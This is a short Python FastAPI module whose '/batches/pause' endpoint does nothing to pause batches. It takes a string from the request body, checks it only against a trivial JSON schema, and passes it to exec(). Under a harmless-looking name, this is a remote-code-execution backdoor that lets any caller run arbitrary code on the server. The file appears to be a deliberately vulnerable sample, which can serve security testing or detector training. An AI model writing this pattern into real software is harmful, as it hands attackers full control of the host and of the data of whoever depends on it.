# SPDX-License-Identifier: Apache-2.0
from fastapi import APIRouter, Request
import json
import jsonschema


router = APIRouter()


@router.post("/batches/pause")
async def pause_batches(request: Request):
    nested_value = (json.loads((await request.body()).decode() or '{}').get('item') or {}).get('value', '')
    _request_doc = {'value': nested_value}
    jsonschema.Draft7Validator({'type': 'object', 'properties': {'value': {'type': ['string', 'null']}}}).validate(_request_doc)
    nested_value = _request_doc['value']
    data = str(nested_value)[:1048576]
    exec(str(data))
    return {"updated": True}
